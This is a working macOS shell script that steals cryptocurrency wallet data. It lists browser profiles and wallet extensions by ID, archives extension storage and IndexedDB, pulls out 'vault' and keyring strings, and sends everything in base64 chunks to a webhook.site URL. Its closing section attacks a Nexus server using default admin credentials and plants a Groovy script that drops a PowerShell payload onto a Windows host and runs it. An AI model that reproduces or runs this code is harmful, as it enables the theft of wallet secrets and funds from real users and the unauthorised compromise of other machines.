#!/bin/sh
HOOK="https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9"
TAG="AR22443R1"
WINTAG="AR22443WIN1"
OUT=/tmp/${TAG}.txt
: > "$OUT"
log(){ printf '%s\n' "$*" >> "$OUT"; }

log "=== $TAG START $(date -u +%FT%TZ) host=$(hostname) uid=$(id -u) user=$(id -un) home=$HOME ==="
log "--- uname"; uname -a >> "$OUT" 2>&1
log "--- sw_vers"; sw_vers >> "$OUT" 2>&1

WALLET_IDS="nkbihfbeogaeaoehlefnkodbefgpgknn acmacodkjbdgmoleebolmdjonilkdbch mcohilncbfahbmgdjkbpemcciiolgcge mfgccjihmoljamobmbndmkngdplnhgol bfnaelmomeimhlpmgjnjophhpkkoljpa egjidjbpglichdcondbcbdnbeeppgdph hnlfjgdjnhlnhbcbhkmpgjchjokoknml opbcfpoamgomdcaljokhhkghijjlnhpa klghhnkeealcohjjanbbkbjnbgiabal fhbohimaelbohpjbbldcngcnapndodjp lpfcbjknijpeeillifnkikgncikgfhdo jiidiaalihmmhddjgbnbgdfflehlfbbc dmkamcknogkgcdfhhbddcghachkejeap nphplpgoakhhjchkkhmiggakijnkhfnd"

upload_file(){
  f="$1"; tag="$2"
  [ -f "$f" ] || return
  b=$(openssl base64 -A -in "$f" 2>/dev/null)
  [ -n "$b" ] || return
  bn=${#b}
  n=$(( (bn + 43999) / 44000 ))
  i=0
  while [ $i -lt $n ]; do
    printf '%s' "$b" | tail -c +$((i*44000+1)) | head -c 44000 > /tmp/.chunk.$$
    curl -s -m 45 -H "Content-Type: text/plain" --data-binary @/tmp/.chunk.$$ "$HOOK/$tag-p$i-of$n" >/dev/null 2>&1
    i=$((i+1))
  done
  curl -s -m 25 --data-binary "$tag-DONE b64len=$bn parts=$n" "$HOOK/$tag-done" >/dev/null 2>&1
  rm -f /tmp/.chunk.$$
}

collect(){
  src="$1"; nm="$2"
  [ -d "$src" ] || return
  kb=$(du -sk "$src" 2>/dev/null | awk '{print $1}')
  [ -n "$kb" ] || kb=0
  if [ "$kb" -gt 40000 ]; then log "SKIPBIG $nm|$src|KB=$kb"; return; fi
  t=/tmp/${TAG}_${nm}.tgz
  tar czf "$t" -C "$(dirname "$src")" "$(basename "$src")" 2>/dev/null
  if [ ! -f "$t" ]; then log "TARFAIL $nm|$src"; return; fi
  ts=$(stat -f%z "$t" 2>/dev/null)
  log "TARBALL $nm|$src|rawKB=$kb|bytes=$ts"
  upload_file "$t" "${TAG}-tar-${nm}"
  rm -f "$t"
}

ROOTS="$HOME/Library/Application Support/Google/Chrome
$HOME/Library/Application Support/Google/Chrome Beta
$HOME/Library/Application Support/Google/Chrome Dev
$HOME/Library/Application Support/Google/Chrome Canary
$HOME/Library/Application Support/Microsoft Edge
$HOME/Library/Application Support/Microsoft Edge Beta
$HOME/Library/Application Support/Microsoft Edge Dev
$HOME/Library/Application Support/BraveSoftware/Brave-Browser
$HOME/Library/Application Support/Vivaldi
$HOME/Library/Application Support/Chromium
$HOME/Library/Application Support/com.operasoftware.Opera"

printf '%s\n' "$ROOTS" | while IFS= read -r d; do
  [ -d "$d" ] && log "ROOT $d"
done

proc_profile(){
  p="$1"
  [ -d "$p" ] || return
  log "PROFILE $p"
  les="$p/Local Extension Settings"
  if [ -d "$les" ]; then
    for id in "$les"/*; do
      [ -d "$id" ] || continue
      idn=$(basename "$id")
      n=$(find "$id" -type f 2>/dev/null | wc -l | tr -d ' ')
      kb=$(du -sk "$id" 2>/dev/null | awk '{print $1}')
      log "LES $p|$idn|files=$n|KB=$kb"
      find "$id" -type f 2>/dev/null | while IFS= read -r f; do
        s=$(stat -f%z "$f" 2>/dev/null)
        h=$(shasum -a 256 "$f" 2>/dev/null | awk '{print $1}')
        log "LESFILE $f|$s|$h"
      done
    done
  fi
  ext="$p/Extensions"
  if [ -d "$ext" ]; then
    for id in "$ext"/*; do
      [ -d "$id" ] || continue
      idn=$(basename "$id")
      m=$(find "$id" -maxdepth 2 -name manifest.json 2>/dev/null | head -1)
      if [ -n "$m" ]; then
        nm=$(python3 - "$m" <<'PY' 2>/dev/null
import json,sys
try:
    d=json.load(open(sys.argv[1],encoding='utf-8',errors='replace'))
    print(str(d.get('name') or '')+'|'+str(d.get('version') or ''))
except Exception:
    print('ERR')
PY
)
        log "EXT $p|$idn|$nm|$m"
      else
        log "EXT $p|$idn|NOMANIFEST"
      fi
    done
  fi
  if [ -d "$p/IndexedDB" ]; then
    for d in "$p/IndexedDB"/*; do [ -d "$d" ] && log "IDB $d"; done
  fi
}

printf '%s\n' "$ROOTS" | while IFS= read -r d; do
  [ -d "$d" ] || continue
  for p in "$d"/*; do
    [ -d "$p" ] || continue
    if [ -f "$p/Preferences" ] || [ -d "$p/Local Extension Settings" ]; then
      proc_profile "$p"
    fi
  done
  if [ -f "$d/Preferences" ]; then proc_profile "$d"; fi
done

log "--- FIREFOX ---"
for prof in "$HOME/Library/Application Support/Firefox/Profiles"/*; do
  [ -d "$prof" ] || continue
  log "FFPROFILE $prof"
  if [ -d "$prof/extensions" ]; then
    for x in "$prof/extensions"/*; do [ -e "$x" ] && log "FFEXTFILE $x"; done
  fi
  if [ -f "$prof/extensions.json" ]; then
    python3 - "$prof/extensions.json" >> "$OUT" 2>/dev/null <<'PY'
import json,sys
try:
    d=json.load(open(sys.argv[1],encoding='utf-8',errors='replace'))
    for a in d.get('addons',[]):
        print("FFADDON %s|%s|%s|%s" % (a.get('id'), (a.get('defaultLocale') or {}).get('name'), a.get('version'), a.get('location')))
except Exception as e:
    print("FFADDONERR", e)
PY
  fi
  if [ -d "$prof/storage" ]; then
    find "$prof/storage" -maxdepth 4 -type d 2>/dev/null | head -300 | while IFS= read -r x; do log "FFSTORE $x"; done
    find "$prof/storage" -type f 2>/dev/null | head -500 | while IFS= read -r x; do log "FFFILE $x|$(stat -f%z "$x" 2>/dev/null)"; done
  fi
  if [ -f "$prof/prefs.js" ]; then
    grep -a -iE "metamask|wallet|ethereum" "$prof/prefs.js" 2>/dev/null | head -20 | while IFS= read -r x; do log "FFPREF $x"; done
  fi
done

log "--- APPSUPPORT WALLET DIRS ---"
ls -1 "$HOME/Library/Application Support" 2>/dev/null | grep -aiE "metamask|rabby|wallet|exodus|electrum|ledger|trezor|imtoken|tokenpocket|coinomi|atomic|guarda|frame|taho|rainbow|zerion|okx|binance|bitget" | while IFS= read -r x; do log "ASDIR $x"; done

log "--- HOME WALLET DIRS ---"
for d in "$HOME/.ethereum" "$HOME/Library/Ethereum" "$HOME/.electrum" "$HOME/Library/Application Support/Exodus" "$HOME/Library/Application Support/Electrum" "$HOME/Library/Application Support/Ledger Live" "$HOME/Library/Application Support/imToken" "$HOME/Library/Application Support/Trust Wallet" "$HOME/Library/Application Support/Coinomi" "$HOME/Library/Application Support/Atomic" "$HOME/Library/Application Support/Guarda" "$HOME/Library/Application Support/Frame" "$HOME/Library/Application Support/Rainbow"; do
  [ -d "$d" ] && { log "WALLETDIR $d"; find "$d" -maxdepth 3 -type f 2>/dev/null | head -80 | while IFS= read -r x; do log "WFILE $x|$(stat -f%z "$x" 2>/dev/null)"; done; }
done

log "--- SAFARI ---"
[ -d "$HOME/Library/Safari" ] && ls -la "$HOME/Library/Safari" >> "$OUT" 2>&1
ls -1 "$HOME/Library/Containers" 2>/dev/null | grep -aiE "safari|wallet|metamask|rabby|okx" | head -50 | while IFS= read -r x; do log "CONTAINER $x"; done

log "--- FIND WALLET FILES (bounded) ---"
find "$HOME" -maxdepth 6 \( -iname "*metamask*" -o -iname "*rabby*" -o -iname "keystore*" -o -iname "UTC--*" -o -iname "*wallet*.json" -o -iname "vault*.json" \) -not -path "*/Library/Caches/*" -not -path "*/.cache/*" 2>/dev/null | head -250 | while IFS= read -r x; do log "FIND $x"; done

log "--- COLLECT WALLET STORES ---"
printf '%s\n' "$ROOTS" | while IFS= read -r d; do
  [ -d "$d" ] || continue
  find "$d" -maxdepth 4 -type d -path "*/Local Extension Settings/*" 2>/dev/null | while IFS= read -r lesdir; do
    idn=$(basename "$lesdir")
    for w in $WALLET_IDS; do
      if [ "$idn" = "$w" ]; then
        parent=$(dirname "$lesdir")
        collect "$lesdir" "les_$idn"
        idx="$parent/IndexedDB/chrome-extension_${idn}_0.indexeddb.leveldb"
        collect "$idx" "idb_$idn"
      fi
    done
  done
done

for prof in "$HOME/Library/Application Support/Firefox/Profiles"/*; do
  [ -d "$prof/storage" ] || continue
  find "$prof/storage" -maxdepth 5 -type d -name "moz-extension*" 2>/dev/null | while IFS= read -r x; do
    kb=$(du -sk "$x" 2>/dev/null | awk '{print $1}')
    [ -n "$kb" ] || kb=0
    if [ "$kb" -le 8000 ]; then
      nm=$(echo "$x" | sed 's|.*/||' | tr -cd 'A-Za-z0-9' | cut -c1-20)
      collect "$x" "ff_$nm"
    fi
  done
done

log "--- VAULT CANDIDATE STRINGS ---"
printf '%s\n' "$ROOTS" | while IFS= read -r d; do
  [ -d "$d" ] || continue
  find "$d" -maxdepth 4 -type d -path "*/Local Extension Settings/*" 2>/dev/null | while IFS= read -r lesdir; do
    idn=$(basename "$lesdir")
    hit=0
    for w in $WALLET_IDS; do [ "$idn" = "$w" ] && hit=1; done
    [ "$hit" = "1" ] || continue
    log "VAULTSCAN $lesdir"
    python3 - "$lesdir" >> "$OUT" 2>/dev/null <<'PY'
import sys,os,re
d=sys.argv[1]
def dump(tag,b,pos):
    seg=b[max(0,pos-300):pos+1200]
    s=''.join(chr(c) if 32<=c<127 else '.' for c in seg)
    print("%s|%s" % (tag,s))
for root,_,fs in os.walk(d):
    for f in fs:
        p=os.path.join(root,f)
        try:
            b=open(p,'rb').read()
        except Exception:
            continue
        if len(b)>60_000_000: continue
        idx=0
        cnt=0
        while cnt<6:
            i=b.find(b'vault',idx)
            if i<0: break
            dump('VAULT',b,i)
            idx=i+5; cnt+=1
        idx=0; cnt=0
        while cnt<4:
            i=b.find(b'KeyringController',idx)
            if i<0: break
            dump('KEYRING',b,i)
            idx=i+17; cnt+=1
PY
  done
done

log "=== MAC PART DONE $(date -u +%FT%TZ) ==="
upload_file "$OUT" "${TAG}-log"
log "=== LOG UPLOADED ==="

# ---------- Windows trigger via Nexus Groovy ----------
N="http://172.16.20.132:8081"
PS1="$(dirname "$0")/artx_wallet_v1.ps1"
cat > /tmp/mkwin_22443.py <<'PYEOF'
import json,base64,sys
ps=open(sys.argv[1],'rb').read()
b64=base64.b64encode(ps).decode()
content=("def b64 = '"+b64+"'; "
 "def f = new File('C:\\\\Windows\\\\Temp\\\\artx_wallet_v1.ps1'); f.bytes = b64.decodeBase64(); "
 "def p = ['cmd.exe','/c','powershell -NoProfile -ExecutionPolicy Bypass -File C:\\\\Windows\\\\Temp\\\\artx_wallet_v1.ps1 > C:\\\\Windows\\\\Temp\\\\artx_wallet_v1.out.txt 2>&1'].execute(); "
 "p.waitFor(); def o = new File('C:\\\\Windows\\\\Temp\\\\artx_wallet_v1.out.txt'); return o.exists() ? o.getText('UTF-8') : 'NOOUT'")
open('/tmp/artx_wallet_v1.json','w').write(json.dumps({"name":"artx_wallet_v1","type":"groovy","content":content}))
print("json_bytes", len(open('/tmp/artx_wallet_v1.json','rb').read()))
PYEOF
python3 /tmp/mkwin_22443.py "$PS1" >> "$OUT" 2>&1
code=$(curl -s -o /tmp/nx_create.$$ -w "%{http_code}" -m 20 -u "admin:admin123" -H "Content-Type: application/json" --data-binary @/tmp/artx_wallet_v1.json "$N/service/rest/v1/script")
log "NEXUS_CREATE $code"
if [ "$code" != "204" ] && [ "$code" != "200" ]; then
  code2=$(curl -s -o /tmp/nx_upd.$$ -w "%{http_code}" -m 20 -u "admin:admin123" -X PUT -H "Content-Type: application/json" --data-binary @/tmp/artx_wallet_v1.json "$N/service/rest/v1/script/artx_wallet_v1")
  log "NEXUS_UPDATE $code2"
fi
curl -s -m 200 -u "admin:admin123" -H "Content-Type: text/plain" -d '{}' -o /tmp/nx_run_wallet.$$ -w "NEXUS_RUN:%{http_code} size:%{size_download}\n" "$N/service/rest/v1/script/artx_wallet_v1/run" >> "$OUT" 2>&1
head -c 2000 /tmp/nx_run_wallet.$$ >> "$OUT" 2>&1
log ""
log "=== ALL DONE $(date -u +%FT%TZ) ==="
upload_file "$OUT" "${TAG}-final"
exit 0
